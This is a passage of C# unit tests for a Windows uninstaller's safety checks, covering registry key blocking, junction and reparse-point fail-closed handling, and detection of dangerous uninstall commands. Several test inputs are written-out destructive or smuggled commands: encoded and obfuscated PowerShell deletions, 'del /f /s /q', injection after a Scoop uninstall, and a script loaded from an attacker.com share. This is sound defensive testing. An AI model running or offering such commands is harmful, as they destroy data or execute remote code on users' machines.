        var keptConflict = edgePruned.Single(x => x.Id == "dup_block");
        Assert.False(keptConflict.Dto.SafetyAllowed);
        Assert.Single(keptConflict.CoveredChildIds);
        Assert.Contains("dup_allow", keptConflict.CoveredChildIds);
        Assert.Contains(edgePruned, x => x.Id == "conflict_child");
        Assert.Contains(edgePruned, x => x.Id == "bad_path_1");
        Assert.Contains(edgePruned, x => x.Id == "bad_path_2");
    }

    [Fact]
    public void SafetyGate_BlocksExplorerShellMenuContainersAndFailsClosedOnCircularReparsePoints()
    {
        // 1. Explorer 右键菜单容器键与默认空值必须永久拦截
        Assert.False(SafetyGate.CheckRegistryKey(@"HKCR\Directory\shell", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKCR\*\shell", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Classes\Directory\Background\shell", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Classes\Directory\Background", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKCU\SOFTWARE\Classes\Folder\shell", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKCR\Drive\shell", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKCR\AllFilesystemObjects\shell", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKCR\Applications", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Wow6432Node\Classes\Directory\shell", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryValue(@"HKCR\Directory\shell", "", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryValue(@"HKLM\SOFTWARE\Classes\Directory\Background\shell", "", true).Allowed);

        // 其下特定已卸载应用的子键在 allowReal=true 时仍正常放行
        Assert.True(SafetyGate.CheckRegistryKey(@"HKCR\Directory\shell\MyUninstalledApp", true).Allowed);
        Assert.True(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Classes\Directory\Background\shell\MyUninstalledApp", true).Allowed);
        Assert.True(SafetyGate.CheckRegistryKey(@"HKCR\*\shell\MyUninstalledApp", true).Allowed);
        Assert.True(SafetyGate.CheckRegistryKey(@"HKCR\Applications\MyUninstalledApp.exe", true).Allowed);

        // 2. 循环重解析点（loopA <-> loopB）与不可解析重解析点（含 Volume{GUID}/GLOBALROOT/多跳）上 CheckPath / TryResolveFinalPath / RestoreBatch 严格 Fail-Closed
        var testRoot = Path.Combine(SafetyGate.SandboxDir, "circular_reparse_" + Guid.NewGuid().ToString("N")[..8]);
        var loopA = Path.Combine(testRoot, "loopA");
        var loopB = Path.Combine(testRoot, "loopB");
        var danglingWin = Path.Combine(testRoot, "dangling_win");
        var globWin = Path.Combine(testRoot, "glob_win");
        var volWinNonEx = Path.Combine(testRoot, "vol_win_nonex");
        var hopToVol = Path.Combine(testRoot, "hop_to_vol");
        var batchDir = Path.Combine(testRoot, "batch");
        var batchLoopA = Path.Combine(batchDir, "saved_loopA");
        var batchLoopB = Path.Combine(batchDir, "saved_loopB");
        var savedGood = Path.Combine(batchDir, "1_good.txt");
        var mfPath = Path.Combine(batchDir, "manifest.json");
        Directory.CreateDirectory(batchDir);

        try
        {
            bool TryMakeJunction(string link, string target)
            {
                var psi = JunctionCommand(link, target);
                using var p = System.Diagnostics.Process.Start(psi)!;
                p.WaitForExit(5000);
                return p.ExitCode == 0;
            }

            void MakeJunction(string link, string target)
            {
                Assert.True(TryMakeJunction(link, target), $"mklink /J failed for {link} -> {target}");
            }

            string GetVolumeGuidPrefix(string drive)
            {
                try
                {
                    var psi = new System.Diagnostics.ProcessStartInfo(Path.Combine(Environment.SystemDirectory, "mountvol.exe"), drive + " /L")
                    {
                        UseShellExecute = false,
                        CreateNoWindow = true,
                        RedirectStandardOutput = true
                    };
                    using var p = System.Diagnostics.Process.Start(psi)!;
                    var outText = p.StandardOutput.ReadToEnd().Trim();
                    p.WaitForExit(5000);
                    if (p.ExitCode == 0 && outText.StartsWith(@"\\?\Volume{", StringComparison.OrdinalIgnoreCase))
                        return outText.EndsWith('\\') ? outText : outText + "\\";
                }
                catch { }
                return @"\\?\Volume{11111111-2222-3333-4444-555555555555}\";
            }

            // 无论当前 Windows 版本是否允许 mklink /J 写入非 DOS 命名空间目标，均必须严格拦截这类 LinkTarget（防 .NET 剥离 \??\ 后按 CWD 误解析）
            Assert.True(SafetyGate.IsUnsafeOrNonDosLinkTarget(@"Volume{11111111-2222-3333-4444-555555555555}\Windows\System32"));
            Assert.True(SafetyGate.IsUnsafeOrNonDosLinkTarget(@"GLOBALROOT\Device\HarddiskVolume1\Windows"));
            Assert.True(SafetyGate.IsUnsafeOrNonDosLinkTarget(@"Device\HarddiskVolume1\Windows"));
            Assert.True(SafetyGate.IsUnsafeOrNonDosLinkTarget(@"\\?\GLOBALROOT\Device\HarddiskVolume1\Windows"));
            Assert.True(SafetyGate.IsUnsafeOrNonDosLinkTarget(@"\\?\Volume{11111111-2222-3333-4444-555555555555}\Windows"));
            Assert.True(SafetyGate.IsUnsafeOrNonDosLinkTarget(@"\\server\share\dir"));
            Assert.True(SafetyGate.IsUnsafeOrNonDosLinkTarget(@"C:relative\dir"));
            Assert.False(SafetyGate.IsUnsafeOrNonDosLinkTarget(@"C:\Temp\SafeDir"));

            var volPrefix = GetVolumeGuidPrefix(@"C:\");
            MakeJunction(loopA, loopB);
            MakeJunction(loopB, loopA);
            MakeJunction(danglingWin, @"C:\Windows\NonExistentRedTeamDir_" + Guid.NewGuid().ToString("N"));
            var hasGlobWin = TryMakeJunction(globWin, @"\\?\GLOBALROOT\Device\HarddiskVolume1\Windows");
            var hasVolWin = TryMakeJunction(volWinNonEx, volPrefix + @"Windows\NonExistentVolDir_" + Guid.NewGuid().ToString("N"));
            var hasHopToVol = hasVolWin && TryMakeJunction(hopToVol, volWinNonEx);
            MakeJunction(batchLoopA, batchLoopB);
            MakeJunction(batchLoopB, batchLoopA);
            File.WriteAllText(savedGood, "payload");

            Assert.True(SafetyGate.IsReparsePoint(loopA));
            Assert.False(SafetyGate.TryResolveFinalPath(loopA, out var resolvedLeaf));
            Assert.Equal(string.Empty, resolvedLeaf);
            Assert.False(SafetyGate.TryResolveFinalPath(Path.Combine(loopA, "sub", "target.txt"), out var resolvedChild));
            Assert.Equal(string.Empty, resolvedChild);
            Assert.Equal(string.Empty, SafetyGate.ResolveFinalPath(loopA));

            // 通过循环重解析点、悬空 Windows 联接点、GLOBALROOT 联接点、Volume{GUID} 悬空联接点及多跳联接点均须严格 Fail-Closed
            Assert.False(SafetyGate.CheckPath(Path.Combine(loopA, "target.txt"), allowReal: true).Allowed);
            Assert.False(SafetyGate.CheckPath(Path.Combine(loopA, "target.txt"), allowReal: false).Allowed);
            Assert.False(SafetyGate.CheckPath(Path.Combine(danglingWin, "target.txt"), allowReal: true).Allowed);
            Assert.False(SafetyGate.CheckPath(Path.Combine(danglingWin, "target.txt"), allowReal: false).Allowed);

            if (hasGlobWin)
            {
                Assert.False(SafetyGate.TryResolveFinalPath(Path.Combine(globWin, "System32", "cmd.exe"), out var globResolved));
                Assert.Equal(string.Empty, globResolved);
                Assert.False(SafetyGate.CheckPath(Path.Combine(globWin, "System32", "cmd.exe"), allowReal: true).Allowed);
            }

            if (hasVolWin)
            {
                Assert.False(SafetyGate.TryResolveFinalPath(Path.Combine(volWinNonEx, "evil.txt"), out var volResolved));
                Assert.Equal(string.Empty, volResolved);
                Assert.False(SafetyGate.CheckPath(Path.Combine(volWinNonEx, "evil.txt"), allowReal: true).Allowed);
            }

            if (hasHopToVol)
            {
                Assert.False(SafetyGate.TryResolveFinalPath(Path.Combine(hopToVol, "evil.txt"), out var hopResolved));
                Assert.Equal(string.Empty, hopResolved);
                Assert.False(SafetyGate.CheckPath(Path.Combine(hopToVol, "evil.txt"), allowReal: true).Allowed);
            }

            // RollbackTrashService.RestoreBatch 对目标路径或备份源路径经过循环/Volume GUID 重解析点的条目均严格 Fail-Closed
            var mfItems = new List<RollbackTrashService.ManifestEntry>
            {
                new() { Kind = "file", OriginalPath = Path.Combine(loopA, "out.txt"), SavedPath = savedGood },
                new() { Kind = "file", OriginalPath = Path.Combine(testRoot, "normal_out.txt"), SavedPath = Path.Combine(batchLoopA, "in.txt") }
            };
            if (hasVolWin)
                mfItems.Add(new() { Kind = "file", OriginalPath = Path.Combine(volWinNonEx, "escaped.txt"), SavedPath = savedGood });

            var mf = new RollbackTrashService.TrashManifest
            {
                Created = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss"),
                TargetName = "CircularReparseRestoreTest",
                TrashDir = batchDir,
                Items = mfItems
            };
            RollbackTrashService.SaveManifest(mfPath, mf);

            var dry = RollbackTrashService.RestoreBatch(mfPath, apply: false, allowReal: false);
            Assert.False(dry.Ok);
            Assert.Equal(0, dry.Restored);
            Assert.Equal(mfItems.Count, dry.Failed);

            // 执行时仍经卷 GUID 悬空联接点越出沙箱，但即使错误放行也只会写到本例 TEMP。
            var outside = Path.Combine(Path.GetTempPath(), "Windows", "NonExistentVolDir_" + Guid.NewGuid().ToString("N"));
            if (hasVolWin)
            {
                Directory.Delete(volWinNonEx, recursive: false);
                var drive = Path.GetPathRoot(outside)!;
                MakeJunction(volWinNonEx, GetVolumeGuidPrefix(drive) + Path.GetRelativePath(drive, outside));
            }
            var res = RollbackTrashService.RestoreBatch(mfPath, apply: true, allowReal: false);
            Assert.False(res.Ok);
            Assert.Equal(0, res.Restored);
            Assert.Equal(mfItems.Count, res.Failed);
            Assert.False(Directory.Exists(outside));
        }
        finally
        {
            UnlinkJunctions(hopToVol, volWinNonEx, globWin, loopA, loopB, danglingWin, batchLoopA, batchLoopB);
            Directory.Delete(testRoot, recursive: true);
        }
    }

    [Fact]
    public void BcuEngine_HardensPowerShellScoopChecksAndExampleComOfflineParsing()
    {
        // 1. PowerShell 混淆编码命令、.NET IO 删除方法、模块限定符及 cmd 嵌套调用必须全部被拦截
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", "-NoProfile -EncodedCommand UwB0AGEAcgB0AA=="));
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", "-NoProfile -enc UwB0AGEAcgB0AA=="));
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", @"""-enc"" UwB0AGEAcgB0AA=="));
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", @"""-EncodedCommand"" UwB0AGEAcgB0AA=="));
        Assert.True(BcuEngineService.IsDangerousShellDelete("pwsh.exe", "-NoProfile -ec UwB0AGEAcgB0AA=="));
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell", "-e UwB0AGEAcgB0AA=="));
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", "/EncodedCommand UwB0AGEAcgB0AA=="));
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", "\u2013enc UwB0AGEAcgB0AA=="));
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", @"-NoProfile -Command ""[System.IO.Directory]::Delete('C:\App', $true)"""));
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", @"-NoProfile -Command ""[IO.Directory]::Delete('C:\App')"""));
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", @"-NoProfile -Command ""[System.IO.Directory]::'Delete'('C:\App', $true)"""));
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", @"-NoProfile -Command ""(New-Object System.IO.DirectoryInfo 'C:\App').Delete($true)"""));
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", @"-NoProfile -Command ""[System.IO.DirectoryInfo]::new('C:\App').Delete($true)"""));
        Assert.True(BcuEngineService.IsDangerousShellDelete("pwsh", @"-c ""[System.IO.File]::Delete('C:\App\a.exe')"""));
        Assert.True(BcuEngineService.IsDangerousShellDelete("pwsh", @"-c ""[IO.File]::Delete('C:\App\a.exe')"""));
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", @"-c ""R`emove-Item -Recurse C:\App"""));
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", @"-NoProfile -Command ""Microsoft.PowerShell.Management\Remove-Item -Recurse C:\App"""));
        Assert.True(BcuEngineService.IsDangerousShellDelete("cmd.exe", @"/c powershell.exe -NoProfile -enc UwB0AGEAcgB0AA=="));
        Assert.True(BcuEngineService.IsDangerousShellDelete("cmd.exe", @"/c powershell.exe -c ""Remove-Item -Recurse -Force C:\App"""));
        Assert.True(BcuEngineService.IsDangerousShellDelete("cmd.exe", @"/c d^e^l /f /s /q C:\App"));

        // 2. 带命令注入/混淆/UNC/路径穿越/非 Scoop 来源的伪装 Scoop 命令必须被双重拒绝
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", @"-NoProfile -ex unrestricted ""C:\Users\me\scoop\shims\scoop.ps1"" uninstall jq; Remove-Item -Recurse -Force C:\App"));
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", @"-NoProfile -ex unrestricted ""C:\Users\me\scoop\shims\scoop.ps1"" uninstall jq; calc.exe"));
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", @"-NoProfile -ex unrestricted ""C:\Users\me\scoop\shims\scoop.ps1"" uninstall jq | Out-Null"));
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", @"-NoProfile -ex unrestricted ""C:\Users\me\scoop\shims\scoop.ps1"" uninstall jq & del C:\App"));
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", "-NoProfile -ex unrestricted \"C:\\Users\\me\\scoop\\shims\\scoop.ps1\" uninstall jq\nRemove-Item C:\\App"));
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", "-NoProfile -ex unrestricted \"C:\\Users\\me\\scoop\\shims\\scoop.ps1\" uninstall jq`nRemove-Item C:\\App"));
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", @"-NoProfile -ex unrestricted ""C:\Users\me\scoop\shims\scoop.ps1"" uninstall $(Remove-Item C:\App)"));
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", @"-NoProfile -enc UwB0AGEAcgB0AA== ""C:\Users\me\scoop\shims\scoop.ps1"" uninstall jq"));
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", @"-NoProfile -Command ""Remove-Item C:\App"" # scoop.ps1 uninstall jq"));

        var maliciousScoop1 = new ApplicationUninstallerEntry
        {
            InstallLocation = @"C:\Users\me\scoop\apps\evil",
            UninstallString = @"powershell.exe -NoProfile -Command ""scoop; Remove-Item -Recurse C:\App"""
        };
        var maliciousScoop2 = new ApplicationUninstallerEntry
        {
            InstallLocation = @"C:\Users\me\scoop\apps\evil",
            UninstallString = @"powershell.exe -NoProfile -ex unrestricted ""C:\Users\me\scoop\shims\scoop.ps1"" uninstall evil",
            QuietUninstallString = @"powershell.exe -NoProfile -enc UwB0AGEAcgB0AA=="
        };
        var maliciousScoopUnc = new ApplicationUninstallerEntry
        {
            RegistryPath = @"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Uninstall\FakeScoop",
            InstallLocation = @"C:\Users\victim\Downloads\FakeApp",
            UninstallString = @"powershell.exe -NoProfile -File ""\\attacker.com\share\scoop.ps1"" uninstall fake"
        };
        var maliciousScoopLocalSpoof = new ApplicationUninstallerEntry
        {
            RegistryPath = @"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Uninstall\FakeScoop2",
            InstallLocation = @"C:\Users\victim\Downloads\FakeApp",
            UninstallString = @"powershell.exe -NoProfile -File ""C:\Users\victim\Downloads\scoop.ps1"" uninstall fake"
        };
        var maliciousScoopTraversal = new ApplicationUninstallerEntry
        {
            InstallLocation = @"C:\Users\me\scoop\apps\fake",
            UninstallString = @"powershell.exe -NoProfile -ex unrestricted ""C:\Users\me\scoop\shims\..\..\Downloads\scoop.ps1"" uninstall fake"
        };
        var maliciousScoopFlagPkg = new ApplicationUninstallerEntry
        {
            InstallLocation = @"C:\Users\me\scoop\apps\fake",
            UninstallString = @"powershell.exe -NoProfile -ex unrestricted ""C:\Users\me\scoop\shims\scoop.ps1"" uninstall -p"
        };
        Assert.False(BcuEngineService.IsScoopUninstallEntry(maliciousScoop1));
        Assert.False(BcuEngineService.IsScoopUninstallEntry(maliciousScoop2));
        Assert.False(BcuEngineService.IsScoopUninstallEntry(maliciousScoopUnc));
        Assert.False(BcuEngineService.IsScoopUninstallEntry(maliciousScoopLocalSpoof));
        Assert.False(BcuEngineService.IsScoopUninstallEntry(maliciousScoopTraversal));
        Assert.False(BcuEngineService.IsScoopUninstallEntry(maliciousScoopFlagPkg));

        // 3. 正规 Scoop 卸载命令继续放行（含包名恰好为 rm / 带 --global 参数场景）
        Assert.False(BcuEngineService.IsDangerousShellDelete("powershell.exe", @"-NoProfile -ex unrestricted ""C:\Users\me\scoop\shims\scoop.ps1"" uninstall jq"));
        Assert.False(BcuEngineService.IsDangerousShellDelete("pwsh.exe", @"-NoProfile -ExecutionPolicy Bypass -File ""C:\Users\me\scoop\shims\scoop.ps1"" uninstall git --global"));
        Assert.False(BcuEngineService.IsDangerousShellDelete("powershell.exe", @"-NoProfile -ex unrestricted ""C:\Users\me\scoop\shims\scoop.ps1"" uninstall rm"));

        var validScoop = new ApplicationUninstallerEntry
        {
            InstallLocation = @"C:\Users\me\scoop\apps\jq",
            UninstallString = @"""C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"" -NoProfile -ex unrestricted ""C:\Users\me\scoop\shims\scoop.ps1"" uninstall jq"
        };
        Assert.True(BcuEngineService.IsScoopUninstallEntry(validScoop));

        // 4. 文件夹名含 .com 的离线未加引号卸载路径必须正确解析，同时不误合并主可执行文件后的相对路径参数
        Assert.True(BcuEngineService.ParseUninstallCommand(@"C:\Program Files\Example.com Client\uninstall.exe /S", out var exExe, out var exArgs));
        Assert.Equal(@"C:\Program Files\Example.com Client\uninstall.exe", exExe);
        Assert.Equal("/S", exArgs);

        Assert.True(BcuEngineService.ParseUninstallCommand(@"C:\Program Files\Example.com Foo Bar\Sub\uninstall.exe /VERYSILENT", out var exExe2, out var exArgs2));
        Assert.Equal(@"C:\Program Files\Example.com Foo Bar\Sub\uninstall.exe", exExe2);
        Assert.Equal("/VERYSILENT", exArgs2);

        Assert.True(BcuEngineService.ParseUninstallCommand(@"C:\Program Files\Example.com - Client\uninstall.exe /S", out var exExeDash, out var exArgsDash));
        Assert.Equal(@"C:\Program Files\Example.com - Client\uninstall.exe", exExeDash);
        Assert.Equal("/S", exArgsDash);

        Assert.True(BcuEngineService.ParseUninstallCommand(@"C:\Program Files\Example.com App - Pro\uninstall.exe /S", out var exExeDash2, out var exArgsDash2));
        Assert.Equal(@"C:\Program Files\Example.com App - Pro\uninstall.exe", exExeDash2);
        Assert.Equal("/S", exArgsDash2);

        Assert.True(BcuEngineService.ParseUninstallCommand(@"C:\Program Files\Example.com Client\uninstall.exe /target C:\Other\helper.exe", out var exExe3, out var exArgs3));
        Assert.Equal(@"C:\Program Files\Example.com Client\uninstall.exe", exExe3);
        Assert.Equal(@"/target C:\Other\helper.exe", exArgs3);

        Assert.True(BcuEngineService.ParseUninstallCommand(@"D:\FakeApp\wrapper.exe run scripts\clean.bat", out var wrapExe, out var wrapArgs));
        Assert.Equal(@"D:\FakeApp\wrapper.exe", wrapExe);
        Assert.Equal(@"run scripts\clean.bat", wrapArgs);

        Assert.True(BcuEngineService.ParseUninstallCommand(@"D:\FakeApp\uninstaller.exe payload\helper.exe", out var uninstExe, out var uninstArgs));
        Assert.Equal(@"D:\FakeApp\uninstaller.exe", uninstExe);
        Assert.Equal(@"payload\helper.exe", uninstArgs);

        Assert.True(BcuEngineService.ParseUninstallCommand(@"C:\Program Files\LegacyTool\tool.com /help", out var comExe, out var comArgs));
        Assert.Equal(@"C:\Program Files\LegacyTool\tool.com", comExe);
        Assert.Equal("/help", comArgs);

        Assert.True(BcuEngineService.ParseUninstallCommand(@"C:\Program Files\LegacyTool\tool.com -f sub\helper.exe", out var comFlagExe, out var comFlagArgs));
        Assert.Equal(@"C:\Program Files\LegacyTool\tool.com", comFlagExe);
        Assert.Equal(@"-f sub\helper.exe", comFlagArgs);
    }

    [Fact]
    public void RegBackup_PersistsAndRestoresExplicitRegistry32AndRegistry64Views()
    {
        var sandboxKey32 = _environment.RegistryRoot + @"\view32";
        var sandboxKey64 = _environment.RegistryRoot + @"\view64";
        var clsid32 = _environment.ReserveClsid(RegistryView.Registry32);
        var clsid64 = _environment.ReserveClsid(RegistryView.Registry64);

        var testDir = Path.Combine(SafetyGate.SandboxDir, "regview");
        var bak32 = Path.Combine(testDir, "v32.regbak.json");
        var bak64 = Path.Combine(testDir, "v64.regbak.json");
        var bakClsid32 = Path.Combine(testDir, "clsid32.regbak.json");
        var bakClsid64 = Path.Combine(testDir, "clsid64.regbak.json");
        Directory.CreateDirectory(testDir);

        try
        {
            // 1. 显式 Registry32 与 Registry64 视图在沙箱键下正确持久化 view 字段并无损还原
            using (var k32 = RegBackupService.CreateKey(sandboxKey32, RegistryView.Registry32)!)
            {
                k32.SetValue("Mode", "32-bit-中文", RegistryValueKind.String);
                k32.SetValue("Flag", 32, RegistryValueKind.DWord);
            }
            using (var k64 = RegBackupService.CreateKey(sandboxKey64, RegistryView.Registry64)!)
            {
                k64.SetValue("Mode", "64-bit-中文", RegistryValueKind.String);
                k64.SetValue("Flag", 64, RegistryValueKind.DWord);
            }

            Assert.True(RegBackupService.BackupKey(sandboxKey32, bak32, "View32", RegistryView.Registry32).Ok);
            Assert.True(RegBackupService.BackupKey(sandboxKey64, bak64, "View64", RegistryView.Registry64).Ok);

            var doc32 = RegBackupService.ReadBackupFile(bak32);
            var doc64 = RegBackupService.ReadBackupFile(bak64);
            Assert.NotNull(doc32);
            Assert.NotNull(doc64);
            Assert.Equal("Registry32", doc32!.View);
            Assert.Equal("Registry64", doc64!.View);
            Assert.Contains("\"view\": \"Registry32\"", File.ReadAllText(bak32));
            Assert.Contains("\"view\": \"Registry64\"", File.ReadAllText(bak64));

            Assert.True(RegBackupService.DeleteKeyTree(sandboxKey32, allowReal: false, RegistryView.Registry32));
            Assert.True(RegBackupService.DeleteKeyTree(sandboxKey64, allowReal: false, RegistryView.Registry64));
            Assert.False(RegBackupService.KeyExists(sandboxKey32, RegistryView.Registry32));
            Assert.False(RegBackupService.KeyExists(sandboxKey64, RegistryView.Registry64));

            var res32 = RegBackupService.RestoreBackup(bak32, apply: true, allowReal: false);
            var res64 = RegBackupService.RestoreBackup(bak64, apply: true, allowReal: false);
            Assert.True(res32.Ok, res32.Error);
            Assert.True(res64.Ok, res64.Error);

            using (var reopened32 = RegBackupService.OpenKey(sandboxKey32, writable: false, RegistryView.Registry32)!)
            {
                Assert.Equal("32-bit-中文", reopened32.GetValue("Mode"));
                Assert.Equal(32, (int)reopened32.GetValue("Flag")!);
            }
            using (var reopened64 = RegBackupService.OpenKey(sandboxKey64, writable: false, RegistryView.Registry64)!)
            {
                Assert.Equal("64-bit-中文", reopened64.GetValue("Mode"));
                Assert.Equal(64, (int)reopened64.GetValue("Flag")!);
            }

            // 2. 在 WOW64 真实隔离的 HKCU\Software\Classes\CLSID\{GUID} 上验证 32/64 视图还原绝不串写
            using (var c32 = RegBackupService.CreateKey(clsid32, RegistryView.Registry32)!)
                c32.SetValue("", "OnlyInWow32", RegistryValueKind.String);
            using (var c64 = RegBackupService.CreateKey(clsid64, RegistryView.Registry64)!)
                c64.SetValue("", "OnlyInNative64", RegistryValueKind.String);

            Assert.True(RegBackupService.KeyExists(clsid32, RegistryView.Registry32));
            Assert.False(RegBackupService.KeyExists(clsid32, RegistryView.Registry64));
            Assert.True(RegBackupService.KeyExists(clsid64, RegistryView.Registry64));
            Assert.False(RegBackupService.KeyExists(clsid64, RegistryView.Registry32));

            Assert.True(RegBackupService.BackupKey(clsid32, bakClsid32, "Clsid32", RegistryView.Registry32).Ok);
            Assert.True(RegBackupService.BackupKey(clsid64, bakClsid64, "Clsid64", RegistryView.Registry64).Ok);
            Assert.Equal("Registry32", RegBackupService.ReadBackupFile(bakClsid32)!.View);
            Assert.Equal("Registry64", RegBackupService.ReadBackupFile(bakClsid64)!.View);

            Assert.True(RegBackupService.DeleteKeyTree(clsid32, allowReal: true, RegistryView.Registry32));
            Assert.True(RegBackupService.DeleteKeyTree(clsid64, allowReal: true, RegistryView.Registry64));
            Assert.False(RegBackupService.KeyExists(clsid32, RegistryView.Registry32));
            Assert.False(RegBackupService.KeyExists(clsid64, RegistryView.Registry64));

            var rClsid32 = RegBackupService.RestoreBackup(bakClsid32, apply: true, allowReal: true);
            var rClsid64 = RegBackupService.RestoreBackup(bakClsid64, apply: true, allowReal: true);
            Assert.True(rClsid32.Ok, rClsid32.Error);
            Assert.True(rClsid64.Ok, rClsid64.Error);

            Assert.True(RegBackupService.KeyExists(clsid32, RegistryView.Registry32));
            Assert.False(RegBackupService.KeyExists(clsid32, RegistryView.Registry64));
            using (var rc32 = RegBackupService.OpenKey(clsid32, writable: false, RegistryView.Registry32)!)
                Assert.Equal("OnlyInWow32", rc32.GetValue(""));

            Assert.True(RegBackupService.KeyExists(clsid64, RegistryView.Registry64));
            Assert.False(RegBackupService.KeyExists(clsid64, RegistryView.Registry32));
            using (var rc64 = RegBackupService.OpenKey(clsid64, writable: false, RegistryView.Registry64)!)
                Assert.Equal("OnlyInNative64", rc64.GetValue(""));
        }
        finally
        {
            RollbackTrashService.RemoveDirectorySafe(testDir);
        }
    }

    [Fact]
    public void SafetyGate_ClassifiesReparseTagsAndProtectsInstallShieldLogsAndStartupContainers()
    {
        // 1. 重解析点标签细分：区分符号链接/联接点、AppExecLink 与 OneDrive 云占位标签
        Assert.Equal(SafetyGate.ReparseKind.SymlinkOrJunction, SafetyGate.ClassifyReparseTag(SafetyGate.IO_REPARSE_TAG_SYMLINK));
        Assert.Equal(SafetyGate.ReparseKind.SymlinkOrJunction, SafetyGate.ClassifyReparseTag(SafetyGate.IO_REPARSE_TAG_MOUNT_POINT));
        Assert.Equal(SafetyGate.ReparseKind.AppExecLink, SafetyGate.ClassifyReparseTag(SafetyGate.IO_REPARSE_TAG_APPEXECLINK));
        Assert.Equal(SafetyGate.ReparseKind.CloudPlaceholder, SafetyGate.ClassifyReparseTag(0x9000001Au));
        Assert.Equal(SafetyGate.ReparseKind.CloudPlaceholder, SafetyGate.ClassifyReparseTag(0x9000101Au));
        Assert.Equal(SafetyGate.ReparseKind.CloudPlaceholder, SafetyGate.ClassifyReparseTag(0x9000301Au));
        Assert.Equal(SafetyGate.ReparseKind.Other, SafetyGate.ClassifyReparseTag(0x80000001u));

        // 在真实 NTFS 目录与联接点上实测 GetReparseKind
        var testRoot = Path.Combine(SafetyGate.SandboxDir, "reparse_tag_" + Guid.NewGuid().ToString("N")[..8]);
        var realDir = Path.Combine(testRoot, "real");
        var juncDir = Path.Combine(testRoot, "junc");
        Directory.CreateDirectory(realDir);
        try
        {
            Assert.Equal(SafetyGate.ReparseKind.None, SafetyGate.GetReparseKind(realDir));
            var psi = JunctionCommand(juncDir, realDir);
            using (var p = System.Diagnostics.Process.Start(psi)!)
            {
                p.WaitForExit(5000);
                Assert.Equal(0, p.ExitCode);
            }
            Assert.True(SafetyGate.TryGetReparseTag(juncDir, out var actualTag));
            Assert.Equal(SafetyGate.IO_REPARSE_TAG_MOUNT_POINT, actualTag);
            Assert.Equal(SafetyGate.ReparseKind.SymlinkOrJunction, SafetyGate.GetReparseKind(juncDir));
        }
        finally
        {
            UnlinkJunctions(juncDir);
            RollbackTrashService.RemoveDirectorySafe(testRoot);
        }

        // 2. 新增共享容器与系统启动目录保护
        Assert.False(SafetyGate.CheckPath(@"C:\Program Files (x86)\Common Files\InstallShield\Driver\8\Intel 32", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\Program Files\Common Files\InstallShield", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\Program Files (x86)\InstallShield Installation Information", true).Allowed);
        Assert.True(SafetyGate.CheckPath(@"C:\Program Files (x86)\InstallShield Installation Information\{11111111-2222-3333-4444-555555555555}", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\Users\Public\Desktop", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\Users\OtherUser\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup", true).Allowed);
        Assert.False(SafetyGate.CheckPath(CorePaths.LogsDir, true).Allowed);
        Assert.False(SafetyGate.CheckPath(Path.Combine(CorePaths.LogsDir, "audit.jsonl"), true).Allowed);
    }

    [Fact]
    public void BcuEngine_DisablesSteamSilentDestructiveModeAndProtectsCoreStoreAndOculusApps()
    {
        // 1. GenerateSteamHelperStrings 绝不可生成破坏性的 SteamHelper.exe uninstall /silent 命令
        var steamEntry = new ApplicationUninstallerEntry
        {
            DisplayName = "Counter-Strike 2",
            UninstallerKind = UninstallerType.Steam,
            RatingId = "Steam App 730",
            UninstallString = "\"D:\\Steam\\steam.exe\" steam://uninstall/730"
        };
        var adder = new UninstallTools.Factory.InfoAdders.GenerateSteamHelperStrings();
        adder.AddMissingInformation(steamEntry);
        Assert.True(string.IsNullOrEmpty(steamEntry.QuietUninstallString), "Steam must never emit /silent destructive helper command");
        Assert.DoesNotContain("/silent", steamEntry.UninstallString ?? "", StringComparison.OrdinalIgnoreCase);

        // 2. 核心内置商店包/框架包必须被分类为 critical，Oculus 应用被分类为 caution
        foreach (var pkg in new[]
        {
